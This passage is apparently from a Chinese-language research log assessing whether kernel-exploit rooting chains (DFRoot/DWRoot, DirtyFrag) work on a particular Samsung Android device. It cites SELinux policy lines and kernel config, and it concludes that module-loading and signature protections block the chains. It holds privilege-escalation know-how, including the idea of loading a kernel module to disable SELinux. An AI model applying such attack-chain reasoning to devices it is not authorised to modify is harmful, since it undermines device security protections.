- `vendor_sepolicy.cil:4981` `(allow vendor_modprobe self (capability (sys_module)))`
- `vendor_sepolicy.cil:4984` `(allow vendor_modprobe vendor_file_30_0 (system (module_load)))`

即 DFRoot/DWRoot 的「confused deputy」后半段在本机策略上是成立的——这条链的设计思路
并非空谈，是值得记录的新情报。

### 52.4 但第二关同样封死：UH_LKM_BLOCK + 签名强制 + EL2

`/proc/config.gz` 实测：
```
CONFIG_UH_LKM_BLOCK=y
CONFIG_MODULE_SIG_FORCE=y
CONFIG_MODULE_SIG=y / CONFIG_MODULE_SIG_ALL=y / CONFIG_MODULE_SIG_SHA512=y
# CONFIG_TLS is not set
CONFIG_SECURITY_SELINUX_DEVELOP=y
CONFIG_INET_ESP=y
# CONFIG_AF_RXRPC is not set
```

§38 已对 vmlinux 全量反汇编证实：`__arm64_sys_init_module@0xffffff80081986c4` /
`finit_module@0xffffff80081988ac` 校验 ELF 后直接
`printk("UH: LKM is not allowed by Samsung security policy.")` → `-ENOEXEC`，
**`load_module` 成功路径被编译期删除，根本没有 callee**。

这是内核态 UH/KDP 强制策略，与调用者处于 `vendor_modprobe` 还是别的域无关。
因此 dfroot.ko 无论写进哪个 vendor .so、无论由谁 exec `/vendor/bin/insmod`，都加载不进内核；
而「置 `selinux_state=false`」必须先让 .ko 进内核才能执行。**后半段死结。**

### 52.5 顺带排除同族 DirtyFrag（CVE-2026-43284）

DFRoot 的另一条页缓存写路径 DirtyFrag 影响 4.11+，本机 4.19.113 在标识区间内，但：
- ESP 分支（`CONFIG_INET_ESP=y` 内置）需要 `CAP_NET_ADMIN` 配置 xfrm SA；
  普通 `shell` 域无此 capability，fake cred 的 net_admin 又被 KDP 不认（§45）。
- RxRPC 分支 `# CONFIG_AF_RXRPC is not set`，且对应提交 2dc334f1 是 2023 年才引入，4.19 无此路径。
- 即便拿到页缓存写原语，仍要过 52.4 的 UH_LKM_BLOCK / MODULE_SIG_FORCE 死结。

### 52.6 判定

**DirtyWrap-Android 在本机确定不可用**，被两道独立硬门槛同时挡死：
1. `CONFIG_TLS` 未开 + 4.19 < 4.20 → 页缓存写原语根本不存在；
2. `UH_LKM_BLOCK=y` + `MODULE_SIG_FORCE=y` + `finit_module` 无成功路径 → 后半段 LKM 加载无解。

这不是「KDP 不认 fake cred」的推论，而是直接的配置与代码级否证。全局结论不变：
不熔断 Knox 的前提下，`u:r:sec_system_init_shell:s0` 仍是能力上限；确定性路线仍为 §46 解锁+自编译。
